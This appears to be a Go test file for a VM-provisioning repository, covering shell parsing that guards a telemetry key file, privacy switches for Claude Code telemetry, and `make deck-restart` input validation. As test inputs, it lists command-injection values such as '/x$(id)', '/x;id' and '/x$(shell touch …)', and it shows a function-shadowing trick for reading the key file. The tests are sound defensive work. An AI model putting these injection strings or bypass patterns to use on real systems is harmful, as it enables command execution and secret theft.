	// Assignment words in front of the command (`FOO=1 set -a`) are the command's environment, not the command: the
	// set after them still runs, and still turns allexport on (issue #777, the reviewer's finding 3).
	for at < len(segment) && telemetryShellAssignmentWord.MatchString(segment[at]) {
		at++
	}

	for at < len(segment) && telemetryAllExportPrefix(segment, at) {
		at++
	}

	if at >= len(segment) || telemetryShellUnquoted(segment[at]) != "set" {
		return "", false
	}

	for i := at + 1; i < len(segment); i++ {
		word := telemetryShellUnquoted(segment[i])
		if word == "--" {
			break
		}

		if !strings.HasPrefix(word, "-") || strings.HasPrefix(word, "--") {
			continue
		}

		flags := word[1:]
		if strings.Contains(flags, "a") {
			return segment[i], true
		}

		if strings.HasSuffix(flags, "o") && i+1 < len(segment) && telemetryShellUnquoted(segment[i+1]) == "allexport" {
			return segment[i] + " " + segment[i+1], true
		}
	}

	return "", false
}

// telemetryAllExportPrefix reports whether the word at one place of a simple command runs the command after it as
// a builtin: `builtin`, `command`, and the `-p` right after `command`.
func telemetryAllExportPrefix(segment []string, at int) bool {
	switch word := telemetryShellUnquoted(segment[at]); word {
	case "builtin", "command":
		return true
	case "-p":
		return at > 0 && telemetryShellUnquoted(segment[at-1]) == "command"
	}

	return false
}

// telemetryShellUnquoted returns one word with the quotes and backslashes the shell removes taken out, as `'set'`,
// `\set` and `s""et` all run `set`.
func telemetryShellUnquoted(word string) string {
	return strings.NewReplacer(`'`, "", `"`, "", `\`, "").Replace(word)
}

// telemetryKeyFileAssignedName returns the name one logical line assigns the key file's path to, when the whole line is
// that assignment in telemetryKeyFileAssignment's shape, with its quotes and its default expansion's braces paired.
func telemetryKeyFileAssignedName(line string) (string, bool) {
	match := telemetryKeyFileAssignment.FindStringSubmatch(strings.TrimSpace(line))
	if match == nil || match[2] != match[5] || (match[3] == "") != (match[4] == "") {
		return "", false
	}

	return match[1], true
}

// telemetryKeyFileExistenceTestOnly returns the first word of one line that names the key file outside an existence
// test, and whether the line names it only inside such tests (a line that names it nowhere is allowed). A function the
// line defines can be the test under the test's own name, `test() { cat "$2"; }; test -f "${key_file}"`, so a line
// that names the key file and defines a function is refused whole.
func telemetryKeyFileExistenceTestOnly(words []string, keyVariables map[string]struct{}) (string, bool) {
	named := false

	for _, word := range words {
		if telemetryKeyFileNames(word, keyVariables) {
			named = true

			break
		}
	}

	if !named {
		return "", true
	}

	if name := telemetryKeyFileFunctionName(words); name != "" {
		return name + "()", false
	}

	for start := 0; start <= len(words); {
		end := start
		for end < len(words) && !telemetryKeyFileSeparator(words[end]) {
			end++
		}

		segment := words[start:end]

		for _, word := range segment {
			if telemetryKeyFileNames(word, keyVariables) && !telemetryKeyFileExistenceTest(segment, keyVariables) {
				return word, false
			}
		}

		start = end + 1
	}

	return "", true
}

// telemetryKeyFileExistenceTest reports whether one simple command is the existence test the switch makes: after the
// keywords if, elif, while, until or !, exactly `[ -f <word> ]` or `test -f <word>`, then only redirections to the null
// device or a descriptor. The operand runs no command substitution and holds no redirection, and it is the one word of
// the command that names the key file. Only -f: the switch tests the file with nothing else.
func telemetryKeyFileExistenceTest(segment []string, keyVariables map[string]struct{}) bool {
	at := 0
	for at < len(segment) && telemetryKeyFileTestKeyword(segment[at]) {
		at++
	}

	rest := segment[at:]

	var tail []string

	switch {
	case len(rest) >= 4 && rest[0] == "[" && rest[1] == "-f" && rest[3] == "]":
		tail = rest[4:]
	case len(rest) >= 3 && rest[0] == "test" && rest[1] == "-f":
		tail = rest[3:]
	default:
		return false
	}

	operand := rest[2]
	if strings.Contains(operand, "$(") || strings.Contains(operand, "`") ||
		strings.ContainsAny(operand, "<>") || !telemetryKeyFileNames(operand, keyVariables) {
		return false
	}

	for i := 0; i < len(tail); i++ {
		switch {
		case telemetryKeyFileNullRedirect.MatchString(tail[i]):
		case telemetryKeyFileSpacedRedirect.MatchString(tail[i]) && i+1 < len(tail) &&
			(tail[i+1] == "/dev/null" || telemetryNullDescriptor(tail[i+1])):
			i++
		default:
			return false
		}
	}

	return true
}

// telemetryKeyFileTestKeyword reports whether one word is a keyword the existence test may follow, as the `if` of
// `if [ -f "${key_file}" ]; then` is.
func telemetryKeyFileTestKeyword(word string) bool {
	switch word {
	case "if", "elif", "while", "until", "!":
		return true
	}

	return false
}

// telemetryKeyFileNames reports whether one word names the key file: the path, a part of it after `/etc/` that the word
// cuts short with no literal path character, the environment variable the path comes from, an indirect expansion,
// whose `${!name}` reaches whatever variable name holds, or the name of a key variable, expanded or bare - `export
// key_file`, `declare -n r=key_file` and `n=key_file` name it as plainly as `"${key_file}"` does.
func telemetryKeyFileNames(word string, keyVariables map[string]struct{}) bool {
	if strings.Contains(word, "otelcol.env") || strings.Contains(word, telemetryKeyFileEnv) ||
		strings.Contains(word, "${!") || telemetryKeyFilePathPart(word) {
		return true
	}

	for name := range keyVariables {
		if telemetryKeyFileHoldsIdentifier(word, name) {
			return true
		}
	}

	return false
}

// telemetryKeyFilePathPart reports whether one word holds the key file's path, whole or cut short anywhere after
// `/etc/` where the next character is no literal path character: a glob, an expansion, a quote, a brace or the word's
// end. `/etc/shift2eu/otelcol.yaml` and `/etc/shift2eu/machine-metrics` leave the path at a letter, so they name another
// file.
func telemetryKeyFilePathPart(word string) bool {
	const from = "/etc/"

	for i := strings.Index(word, from); i >= 0; {
		rest := word[i:]

		common := 0
		for common < len(rest) && common < len(telemetryKeyFileVMPath) && rest[common] == telemetryKeyFileVMPath[common] {
			common++
		}

		if common == len(telemetryKeyFileVMPath) || common == len(rest) || !telemetryKeyFileLiteralPathByte(rest[common]) {
			return true
		}

		next := strings.Index(word[i+1:], from)
		if next < 0 {
			break
		}

		i += 1 + next
	}

	return false
}

// telemetryKeyFileLiteralPathByte reports whether one character can stand for itself in a path the switch spells.
func telemetryKeyFileLiteralPathByte(c byte) bool {
	return c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' ||
		c == '.' || c == '_' || c == '-' || c == '/'
}

// telemetryKeyFileHoldsIdentifier reports whether a word holds a name as a whole identifier: no letter, digit or
// underscore on either side, so `key_file2` does not hold `key_file`, while `$key_file`, `${key_file}`, `r=key_file`
// and `key_file` itself do.
func telemetryKeyFileHoldsIdentifier(word, name string) bool {
	for from := 0; from < len(word); {
		at := strings.Index(word[from:], name)
		if at < 0 {
			return false
		}

		at += from
		end := at + len(name)

		if (at == 0 || !telemetryKeyFileIdentifierByte(word[at-1])) &&
			(end == len(word) || !telemetryKeyFileIdentifierByte(word[end])) {
			return true
		}

		from = at + 1
	}

	return false
}

// telemetryKeyFileIdentifierByte reports whether one character can be part of a shell name.
func telemetryKeyFileIdentifierByte(c byte) bool {
	return c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '_'
}

// telemetryKeyFileLines splits a script into logical lines as the shell reads them: a backslash at the end of a line
// continues it on the next, and a comment starts at the # that begins a word outside the quotes, so the # of a quoted
// pattern and of ${PARAM#x} stays code. Each line keeps the number of the physical line it starts on.
func telemetryKeyFileLines(text string) []telemetryKeyFileLine {
	var (
		lines []telemetryKeyFileLine
		line  strings.Builder
	)

	number := 0

	for i, physical := range strings.Split(text, "\n") {
		if number == 0 {
			number = i + 1
		}

		continued := telemetryKeyFileContinues(physical)
		if continued {
			physical = physical[:len(physical)-1]
		}

		line.WriteString(physical)

		if continued {
			continue
		}

		lines = append(lines, telemetryKeyFileLine{number: number, text: telemetryKeyFileCode(line.String())})

		line.Reset()

		number = 0
	}

	if number != 0 {
		lines = append(lines, telemetryKeyFileLine{number: number, text: telemetryKeyFileCode(line.String())})
	}

	return lines
}

// telemetryKeyFileCode drops the shell comment from one logical line.
func telemetryKeyFileCode(line string) string {
	if hash := shellCommentStart(line); hash >= 0 {
		return line[:hash]
	}

	return line
}

// telemetryKeyFileContinues reports whether a physical line ends in a backslash the shell reads as a continuation: a
// backslash the character before it does not escape.
func telemetryKeyFileContinues(line string) bool {
	backslashes := 0

	for i := len(line) - 1; i >= 0 && line[i] == '\\'; i-- {
		backslashes++
	}

	return backslashes%2 == 1
}

// telemetryKeyFileFunctionName returns the name of the function one line defines, or "" when it defines none: the
// shell takes a name followed by `()` or `( )`, and the keyword `function` followed by a name. A name is an identifier
// or the `[` the test command is spelled with, which bash accepts as a function's name too.
func telemetryKeyFileFunctionName(words []string) string {
	for at, word := range words {
		if word == "function" && at+1 < len(words) && telemetryKeyFileFunctionNameWord(words[at+1]) {
			return words[at+1]
		}

		if at+2 < len(words) && telemetryKeyFileFunctionNameWord(word) && words[at+1] == "(" && words[at+2] == ")" {
			return word
		}
	}

	return ""
}

// telemetryKeyFileFunctionNameWord reports whether one word can be a function's name: an identifier, or the `[` the
// test command is spelled with.
func telemetryKeyFileFunctionNameWord(word string) bool {
	return word == "[" || telemetryShellIdentifier.MatchString(word)
}

// telemetryKeyFileSeparator reports whether one word starts a command of its own, as the shell's `;`, `&`, `&&`, `||`,
// `|`, `(` and `)` do: each is a word of its own in a line's words, so a run between two of them is one simple command.
func telemetryKeyFileSeparator(word string) bool {
	switch word {
	case ";", "&", "&&", "||", "|", "(", ")":
		return true
	}

	return false
}

// telemetryNullDescriptor reports whether a redirection's target duplicates a file descriptor, as `&1` and `&2` do.
func telemetryNullDescriptor(target string) bool {
	digits, descriptor := strings.CutPrefix(target, "&")
	if !descriptor || digits == "" {
		return false
	}

	for _, digit := range digits {
		if digit < '0' || digit > '9' {
			return false
		}
	}

	return true
}

// telemetryShellWords returns the words one line of a shell script holds, with the shell's control operators as words of
// their own: `;`, `&&`, `||`, `|`, `&`, `(` and `)` each start a command of their own, the shell splits a line on the
// whitespace outside the quotes and on those characters, and a `$(`, which opens a command substitution of its own, is
// one word with its `$(`. A quoted string is one word, with its quotes, and a character a backslash escapes stays in
// the word its backslash is in, as `\ ` is. An `&` beside a `<` or a `>` stays in the word, so `2>&1` and `&>/dev/null`
// are the one redirection they are.
func telemetryShellWords(line string) []string {
	var (
		words []string
		word  strings.Builder
	)

	flush := func() {
		if word.Len() > 0 {
			words = append(words, word.String())

			word.Reset()
		}
	}

	emit := func(operator string) {
		flush()

		words = append(words, operator)
	}

	var quote byte

	for i := 0; i < len(line); i++ {
		switch c := line[i]; {
		case c == '\\' && quote != '\'':
			word.WriteByte(c)

			if i+1 < len(line) {
				i++
				word.WriteByte(line[i])
			}
		case quote != 0:
			word.WriteByte(c)

			if c == quote {
				quote = 0
			}
		case c == '\'' || c == '"':
			quote = c
			word.WriteByte(c)
		case c == '$' && i+1 < len(line) && line[i+1] == '(':
			emit("$(")
			i++
		case c == '&':
			if telemetryJoinsAmpersand(word.String(), line, i) {
				word.WriteByte(c)

				break
			}

			operator := "&"

			if i+1 < len(line) && line[i+1] == '&' {
				operator = "&&"
				i++
			}

			emit(operator)
		case c == '|':
			operator := "|"

			if i+1 < len(line) && line[i+1] == '|' {
				operator = "||"
				i++
			}

			emit(operator)
		case c == ' ' || c == '\t':
			flush()
		case c == ';' || c == '(' || c == ')':
			emit(string(c))
		default:
			word.WriteByte(c)
		}
	}

	flush()

	return words
}

// telemetryJoinsAmpersand reports whether the `&` at one position is part of a redirection rather than a control
// operator: `&>` redirects both streams, and the `&` after a `<` or a `>` is the file descriptor a redirect duplicates.
func telemetryJoinsAmpersand(word, line string, at int) bool {
	if at+1 < len(line) && line[at+1] == '>' {
		return true
	}

	if word == "" {
		return false
	}

	last := word[len(word)-1]

	return last == '<' || last == '>'
}

// TestTelemetryContentSwitchesStayUnset scans the provisioning, the switch and the Collector's configuration for
// the content switches Claude Code offers (PRD #646's Privacy section): all of them are off by default and
// nothing here may set one, or prompts, responses, tool arguments and raw API bodies would reach Honeycomb. The
// header may only appear with the ${env:HONEYCOMB_API_KEY} reference, which is a variable, never a value.
func TestTelemetryContentSwitchesStayUnset(t *testing.T) {
	t.Parallel()

	for _, file := range []string{limaTemplateRepoPath, telemetrySwitchScriptPath, otelcolConfigRepoPath} {
		text := readRepoFile(t, file)

		for _, name := range telemetryContentSwitches {
			if strings.Contains(text, name) {
				t.Errorf("%s names %q: the content switches stay unset, so no prompt, response, tool argument or raw API body leaves the VM; the Collector's trim is the second fence, not a substitute (PRD #646's Privacy section)",
					file, name)
			}
		}

		if got, references := strings.Count(text, "x-honeycomb-team"), strings.Count(text, otelcolKeyReference); got > references {
			t.Errorf("%s names x-honeycomb-team %d time(s) but %q %d time(s): the header may only carry the reference %q the Collector resolves from its own environment file, never a value (CLAUDE.md rule 3, PRD #646 decisions 4 and 5)",
				file, got, otelcolKeyReference, references, otelcolKeyReference)
		}
	}
}

// TestMakeDeckRestartRunsTheSandboxsTelemetrySwitch pins issue #766: make deck-restart runs the switch the
// Makefile's DECK_TELEMETRY_SWITCH variable names, never the installed, root-owned copy at a path of its own. The
// tests fake limactl, so a deck-restart run executes the VM's command on the machine the tests run on: while the
// recipe named the installed path itself, the VM - where provisioning installs that switch - ran the real switch,
// whose systemctl calls landed in a test that pins the reload and the restart alone, and CI, where the file is
// absent, passed. The sandbox hands make a path inside the sandbox (baseEnv), so neither case depends on the
// machine any more, and a test can put a switch of its own there to pin the switch branch.
func TestMakeDeckRestartRunsTheSandboxsTelemetrySwitch(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name string
		// writeSwitch puts the fake switch at the path DECK_TELEMETRY_SWITCH names; without it, that path holds
		// nothing, as it does in a VM provisioned before the switch existed.
		writeSwitch bool
		wantSwitch  int
	}{
		{name: "the sandbox's switch is there", writeSwitch: true, wantSwitch: 1},
		// Issue #766's regression case, and it overlaps TestMakeDeckRestartReloadsDropInsBeforeTheRestart on purpose:
		// while the recipe named the installed path itself, this run was the one that ran the real switch, whose
		// systemctl calls landed in that test's argv log, and this case passed on CI, where the installed file is
		// absent.
		{name: "the sandbox's switch is missing", writeSwitch: false, wantSwitch: 0},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			sb := newSandbox(t)
			sb.useFakeSystemctl(t)

			switchPath := sb.telemetrySwitchPath()

			if tc.writeSwitch {
				switchPath = sb.writeFakeTelemetrySwitch(t)
			}

			stdout, stderr, err := runMake(t, []string{"deck-restart"}, sb.baseEnv())
			if err != nil {
				t.Fatalf("make deck-restart: %v\nstdout: %s\nstderr: %s", err, stdout, stderr)
			}

			log := sb.argvLogText(t)

			if calls := invocations(log, "telemetry-switch"); len(calls) != tc.wantSwitch {
				t.Errorf("make deck-restart ran the switch %s names (%s) %d time(s), want %d: the recipe must run the switch that variable names, so the sandbox points it at a path of its own and no deck-restart test runs whatever the machine the tests run on has installed (issue #766)\nargv log:\n%s",
					telemetrySwitchMakeVar, switchPath, len(calls), tc.wantSwitch, log)
			}

			// Whatever the switch branch did, the reload and the restart are the whole of what the user manager is
			// asked for: the installed switch asks for more (it disables, enables and restarts the per-run resource
			// collector too), so a run that reached it is caught here as well (issues #234 and #766).
			var got []string

			for _, args := range invocations(log, "systemctl") {
				got = append(got, "systemctl "+strings.Join(args, " "))
			}

			want := []string{
				"systemctl --user daemon-reload",
				"systemctl --user restart dot-agent-deck.service",
			}

			if !slices.Equal(want, got) {
				t.Errorf("make deck-restart asks the VM's user manager for %v, want %v: it runs the switch %s names and then reloads the units before it restarts dot-agent-deck.service, and the installed switch, which asks the user manager for more, never runs (issues #234 and #766)",
					got, want, telemetrySwitchMakeVar)
			}

			// The switch runs before the reload and the restart, not after them: the daemon that comes back then has
			// the environment the switch wrote, and every agent it starts the same (PRD #646 decision 4). The argv log
			// holds every call of every fake in the order it ran, and no tool's own invocations alone can say which of
			// two tools ran first, so the whole log is read (telemetryRecordedCalls).
			if !tc.writeSwitch {
				return
			}

			recorded := telemetryRecordedCalls(t, log)
			switchAt := logCallAt(recorded, "telemetry-switch", nil)

			if switchAt < 0 {
				t.Errorf("make deck-restart ran no switch although the switch %s names is executable, so nothing applied the key file before the daemon restarts: the agents the restart starts then keep the OTEL_* environment the deck had before (PRD #646 decision 4, issue #766)\nargv log:\n%s",
					telemetrySwitchMakeVar, log)
			}

			for _, then := range []struct {
				call string
				tool string
				args []string
			}{
				{call: "systemctl --user daemon-reload", tool: "systemctl", args: []string{"--user", "daemon-reload"}},
				{call: "systemctl --user restart dot-agent-deck.service", tool: "systemctl", args: []string{"--user", "restart", "dot-agent-deck.service"}},
			} {
				if at := logCallAt(recorded, then.tool, then.args); switchAt >= 0 && at >= 0 && switchAt > at {
					t.Errorf("make deck-restart ran the switch %s names at call %d, after `%s` at call %d: the switch has to run before the reload and the restart, or the daemon and every agent it starts keep the OTEL_* environment the deck had before the key file was applied (PRD #646 decision 4, issue #766)\nargv log:\n%s",
						telemetrySwitchMakeVar, switchAt, then.call, at, log)
				}
			}
		})
	}
}

// logCallAt returns where in the argv log the first call of tool with exactly args ran, and -1 when it never did:
// the log holds every fake's calls in the order they ran, so a place in it is the run's own order (PRD #646
// decision 4, issue #766).
func logCallAt(calls []telemetryRecordedCall, tool string, args []string) int {
	for i, call := range calls {
		if call.tool == tool && slices.Equal(call.args, args) {
			return i
		}
	}

	return -1
}

// deckTelemetrySwitchMarker and deckTelemetrySwitchRule are what a refused run has to say on stderr: the variable's
// name and the rule it broke. The recipe hands the value to the VM, which runs it as a program, so the check may
// refuse everything that is no absolute path of the characters a path needs, and nothing else - a value of that
// shape must still run (TestMakeDeckRestartRunsTheSandboxsTelemetrySwitch) (issue #766's review and audit).
const (
	deckTelemetrySwitchMarker = "invalid DECK_TELEMETRY_SWITCH"
	deckTelemetrySwitchRule   = "a telemetry switch path is an absolute path of letters, digits and '.', '_', '-' and '/' only"
)

// invalidDeckTelemetrySwitches are the values make deck-restart may not accept, each named for what it is. The
// value reaches the VM, which runs it as a program, and the host shell pastes it into its own command line, so a
// value the check lets through is a command or a broken quoting the maintainer did not mean: a single quote ends the
// host shell's own quoting, and a $(...), a backtick or a '"' is code the VM's sh runs as soon as the value stands
// in a script. The relative name and the empty value are the two shapes the variable falls into when it is set by
// hand, and both run something other than the switch the recipe is meant to run.
var invalidDeckTelemetrySwitches = []struct {
	name  string
	value string
}{
	{name: "a path with a single quote", value: "/x'y"},
	{name: "a path with a command substitution", value: "/x$(id)"},
	{name: "a path with a backtick", value: "/x`id`"},
	{name: "a path with a double quote", value: `/x"y`},
	{name: "a path with a semicolon", value: "/x;id"},
	{name: "a path with a space", value: "/a b"},
	// A tab is whitespace like the space above, and make splits words on blanks: the strip test has to refuse it
	// for the check to keep one word the VM's sh runs as one argument (issue #766's review).
	{name: "a path with a tab", value: "/a\tb"},
	{name: "a relative path", value: "telemetry-switch.sh"},
	{name: "an empty path", value: ""},
}

// TestMakeDeckRestartRefusesAnUnsafeTelemetrySwitch pins issue #766's second half: make deck-restart refuses a
// DECK_TELEMETRY_SWITCH that is no absolute path of letters, digits and . _ - / before it runs anything, naming the
// variable and the rule on stderr. The recipe hands the value to the VM's sh, so a value the check lets through is
// one the maintainer meant as data and the shells may read as code: the refusal is what keeps the host shell's
// quoting whole and puts no command substitution in the VM's script. The value is refused on make's command line,
// which is how a maintainer sets it, and in make's environment, which is how this package's sandbox and a host's
// direnv hand it over; a run that is refused reaches none of the fakes, so no limactl and no systemctl runs
// (issue #766's review: the name was too generic to inherit, and the value went into shell code unchecked).
func TestMakeDeckRestartRefusesAnUnsafeTelemetrySwitch(t *testing.T) {
	t.Parallel()

	deliveries := []struct {
		how string
		run func(t *testing.T, sb *sandbox, value string) (string, string, error)
	}{
		{
			how: "on make's command line",
			run: func(t *testing.T, sb *sandbox, value string) (string, string, error) {
				t.Helper()

				return runMake(t, []string{telemetrySwitchMakeVar + "=" + value, "deck-restart"}, sb.baseEnv())
			},
		},
		{
			how: "in make's environment",
			run: func(t *testing.T, sb *sandbox, value string) (string, string, error) {
				t.Helper()

				env := sb.baseEnv()
				env[telemetrySwitchMakeVar] = value

				return runMake(t, []string{"deck-restart"}, env)
			},
		},
	}

	for _, bad := range invalidDeckTelemetrySwitches {
		for _, delivery := range deliveries {
			t.Run(bad.name+" "+delivery.how, func(t *testing.T) {
				t.Parallel()

				sb := newSandbox(t)
				sb.useFakeSystemctl(t)

				stdout, stderr, err := delivery.run(t, sb, bad.value)
				if err == nil {
					t.Errorf("make deck-restart with %s set %s to %s (%q) exited 0: the recipe hands the value to the VM, which runs it as a program, so a value that is no absolute path of letters, digits and . _ - / must stop the target before limactl runs - a single quote breaks the host shell's quoting of the recipe's own command line, and a $(...) or a backtick is a command the VM's sh runs (issue #766's review and audit)\nstdout: %s\nstderr: %s",
						telemetrySwitchMakeVar, delivery.how, bad.name, bad.value, stdout, stderr)
				}

				for _, want := range []string{deckTelemetrySwitchMarker, deckTelemetrySwitchRule} {
					if !strings.Contains(stderr, want) {
						t.Errorf("make deck-restart with %s set %s to %s (%q) does not say %q on stderr, so a maintainer cannot tell which variable to fix nor what a telemetry switch path may hold (issue #766's review and audit)\nstdout: %s\nstderr: %s",
							telemetrySwitchMakeVar, delivery.how, bad.name, bad.value, want, stdout, stderr)
					}
				}

				// Every command the recipe runs goes through a fake that records it, so a log holding one is a run that
				// reached limactl - or a systemctl - with a value the check was supposed to stop first.
				if recorded := sb.argvLogText(t); strings.Contains(recorded, "tool=") {
					t.Errorf("make deck-restart with %s set %s to %s (%q) ran a command although it must refuse the value first: the reload and the restart of a refused run go nowhere, and a value that reached limactl is a value in the VM (issue #766's review and audit)\nrecorded commands:\n%s",
						telemetrySwitchMakeVar, delivery.how, bad.name, bad.value, recorded)
				}
			})
		}
	}
}

// TestMakeDeckRestartReadsTheTelemetrySwitchRawBeforeTheFirstShell pins the reading the refusal above rests on
// (issue #766's audit, LOW): make hands every exported variable - a command-line one included - to each $(shell ...)
// it runs while it parses, expanding it there, so a value that is make code runs before the check can refuse it
// unless make has already collapsed it to its raw text. LIMA_INSTANCE is fixed in the Makefile's first block, ahead
// of the first $(shell ...), for that reason; DECK_TELEMETRY_SWITCH has to be read raw before that same point.
func TestMakeDeckRestartReadsTheTelemetrySwitchRawBeforeTheFirstShell(t *testing.T) {
	t.Parallel()

	body := readRepoFile(t, makefilePath)

	rawRead := "override " + telemetrySwitchMakeVar + " := $(value " + telemetrySwitchMakeVar + ")"
	rawAt := strings.Index(body, rawRead)
	if rawAt < 0 {
		t.Fatalf("%s holds no %q line, so make keeps expanding the value wherever it is named - a value of make code then runs as make code before the deck-restart check sees it (issue #766's audit):\n%s",
			makefilePath, rawRead, body[:min(len(body), 4000)])
	}

	shellAt := firstShellCall(body)
	if shellAt < 0 {
		t.Fatalf("%s runs no $(shell ...) at all, which no make that reads go.mod, the git identity or the version does: the check this test rests on would pass for a file it never read (issue #766's audit)",
			makefilePath)
	}

	if shellAt < rawAt {
		t.Errorf("%s reads %s raw at byte %d, after its first $(shell ...) at byte %d (line %d): make exports a command-line variable to every $(shell ...) it runs while it parses, expanding its value to do so, so a value such as '/x$(shell touch <path>)' runs that shell before the deck-restart check refuses it - the value has to be read raw in the Makefile's first block, where LIMA_INSTANCE's is, so no make code in it runs at all (issue #766's audit, LOW)\nfirst $(shell ...):\n%s",
			makefilePath, telemetrySwitchMakeVar, rawAt, shellAt, lineOf(body, shellAt), strings.TrimSpace(lineAt(body, shellAt)))
	}
}

// TestMakeDeckRestartRunsNoShellCodeFromTheTelemetrySwitch pins the same finding where a maintainer sees it: a
// DECK_TELEMETRY_SWITCH set on make's command line to make code that does something visible - here a $(shell touch)
// that writes a marker inside the sandbox - must neither run that code nor be accepted, so the run writes no marker
// and still stops with the refusal. The value arrives on the command line alone, not in the environment: a
// command-line variable is what make exports on its own (issue #766's audit, LOW).
func TestMakeDeckRestartRunsNoShellCodeFromTheTelemetrySwitch(t *testing.T) {
	t.Parallel()

	sb := newSandbox(t)
	sb.useFakeSystemctl(t)

	marker := filepath.Join(sb.root, "expanded")
	value := "/x$(shell touch " + marker + ")"

	stdout, stderr, err := runMake(t, []string{telemetrySwitchMakeVar + "=" + value, "deck-restart"}, sb.baseEnv())

	// The marker is what the value's make code would leave behind: the run either ran it or did not, and an error
	// reading the marker's place is no answer either way.
	switch _, statErr := os.Stat(marker); {
	case statErr == nil:
		t.Errorf("make deck-restart with %s set on its command line to %q wrote the marker %s, so the value's $(shell touch) ran as make code: make hands a command-line variable to every $(shell ...) it runs while it parses, expanding the still-recursive value to do so, and %s is read raw only after all of them - a value of make code has to run nothing at all, which reading it raw in the Makefile's first block gives (issue #766's audit, LOW)\nstdout: %s\nstderr: %s",
			telemetrySwitchMakeVar, value, marker, telemetrySwitchMakeVar, stdout, stderr)
	case !errors.Is(statErr, fs.ErrNotExist):
		t.Fatalf("stat %s: %v", marker, statErr)
	}

	if err == nil {
		t.Errorf("make deck-restart with %s set on its command line to %q exited 0: its value is no absolute path of letters, digits and . _ - /, so it must be refused before any of the recipe's commands runs (issue #766's review and audit)\nstdout: %s\nstderr: %s",
			telemetrySwitchMakeVar, value, stdout, stderr)
	}

	for _, want := range []string{deckTelemetrySwitchMarker, deckTelemetrySwitchRule} {
		if !strings.Contains(stderr, want) {
			t.Errorf("make deck-restart with %s set on its command line to %q does not say %q on stderr, so a maintainer cannot tell which variable to fix nor what a telemetry switch path may hold (issue #766's review and audit)\nstdout: %s\nstderr: %s",
				telemetrySwitchMakeVar, value, want, stdout, stderr)
		}
	}

	if recorded := sb.argvLogText(t); strings.Contains(recorded, "tool=") {
		t.Errorf("make deck-restart with %s set on its command line to %q ran a command although it must refuse the value first: the reload and the restart of a refused run go nowhere, and a value that reached limactl is a value in the VM (issue #766's review and audit)\nrecorded commands:\n%s",
			telemetrySwitchMakeVar, value, recorded)
	}
}

// TestMakeDeckRestartRunsNoDirectoryAsTheTelemetrySwitch pins issue #766's directory finding: the recipe runs the
// switch only while the path is executable, and `[ -x <path> ]` is true for a directory, so a value that names one
// hands the VM's sh a directory to run - which fails, and the recipe then reports "the telemetry switch failed" for
// a switch that does not exist. A directory is no switch: the run has to skip it silently and still reload the units
// and restart dot-agent-deck.service, so a path that is no switch file at all costs the restart nothing (issue
// #766's review).
func TestMakeDeckRestartRunsNoDirectoryAsTheTelemetrySwitch(t *testing.T) {
	t.Parallel()

	sb := newSandbox(t)
	sb.useFakeSystemctl(t)

	switchPath := sb.telemetrySwitchPath()
	if err := os.MkdirAll(switchPath, 0o700); err != nil {
		t.Fatalf("create the directory %s: %v", switchPath, err)
	}

	stdout, stderr, err := runMake(t, []string{"deck-restart"}, sb.baseEnv())
	if err != nil {
		t.Fatalf("make deck-restart with %s naming the directory %s: %v\nstdout: %s\nstderr: %s",
			telemetrySwitchMakeVar, switchPath, err, stdout, stderr)
	}

	if strings.Contains(stderr, deckTelemetrySwitchFailedMarker) {
		t.Errorf("make deck-restart with %s naming the directory %s reports %q: the recipe runs the switch only when the path is executable, and `[ -x` is true for a directory, so the VM's sh was handed a directory to run and failed - a directory is no switch, so the run has to skip it as it skips a missing one, and the failure line is for a switch that ran and failed (issue #766's review)\nstdout: %s\nstderr: %s",
			telemetrySwitchMakeVar, switchPath, deckTelemetrySwitchFailedMarker, stdout, stderr)
	}

	log := sb.argvLogText(t)

	if calls := invocations(log, "telemetry-switch"); len(calls) != 0 {
		t.Errorf("make deck-restart with %s naming the directory %s ran the switch %d time(s), want 0: a directory is no switch to run (issue #766's review)\nargv log:\n%s",
			telemetrySwitchMakeVar, switchPath, len(calls), log)
	}

	var got []string

	for _, args := range invocations(log, "systemctl") {
		got = append(got, "systemctl "+strings.Join(args, " "))
	}

	want := []string{
		"systemctl --user daemon-reload",
		"systemctl --user restart dot-agent-deck.service",
	}

	if !slices.Equal(want, got) {
		t.Errorf("make deck-restart with %s naming the directory %s asks the VM's user manager for %v, want %v: a path that is no switch file must cost the run nothing - the units are reloaded and the daemon restarts, or a maintainer whose DECK_TELEMETRY_SWITCH names a directory never gets the new environment (issue #766's review)\nargv log:\n%s",
			telemetrySwitchMakeVar, switchPath, got, want, log)
	}
}

// deckTelemetrySwitchFailedMarker is what the deck-restart recipe says when the switch it ran failed: the line a run
// whose path is no switch at all may not print, because nothing failed (issue #766's review).
const deckTelemetrySwitchFailedMarker = "the telemetry switch failed"

// deckTelemetrySwitchRanMarker is what the switch the test below writes prints on both of its streams when it runs,
// so a run's own output says where in it the switch ran: the notice naming the switch may go to either stream, and
// each stream keeps its own order (issue #769).
const deckTelemetrySwitchRanMarker = "telemetry-switch-ran"

// deckTelemetrySwitchNoticeSwitch is the switch TestMakeDeckRestartSaysWhichTelemetrySwitchItRuns puts at the path it
// names: it records that it ran and its argv, and prints deckTelemetrySwitchRanMarker on stdout and on stderr, so the
// run's output holds the switch's place without a Collector, a unit or a key file of the machine the tests run on
// (issue #769).
const deckTelemetrySwitchNoticeSwitch = `#!/bin/sh
{
  printf 'tool=telemetry-switch\n'
  for a in "$@"; do printf 'arg=%s\n' "$a"; done
} >> "${SHIFT2EU_TEST_ARGV_LOG:?set SHIFT2EU_TEST_ARGV_LOG}"
printf '%s\n' "telemetry-switch-ran"
printf '%s\n' "telemetry-switch-ran" >&2
exit 0
`

// writeNoticeTelemetrySwitch writes deckTelemetrySwitchNoticeSwitch at telemetrySwitchPath and returns the path: the
// switch a test that lets one run puts where the variable it hands make names it (issue #769).
func (sb *sandbox) writeNoticeTelemetrySwitch(t *testing.T) string {
	t.Helper()

	path := sb.telemetrySwitchPath()

	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatalf("create %s: %v", filepath.Dir(path), err)
	}

	writeFileMode(t, path, []byte(deckTelemetrySwitchNoticeSwitch), 0o700)

	return path
}

// TestMakeDeckRestartSaysWhichTelemetrySwitchItRuns pins issue #769: DECK_TELEMETRY_SWITCH takes a value from make's
// environment and from its command line as well as from the Makefile's own default, so a stray export - in a shell,
// in a direnv .envrc - silently changes which program make deck-restart runs as the VM user. A run whose value is
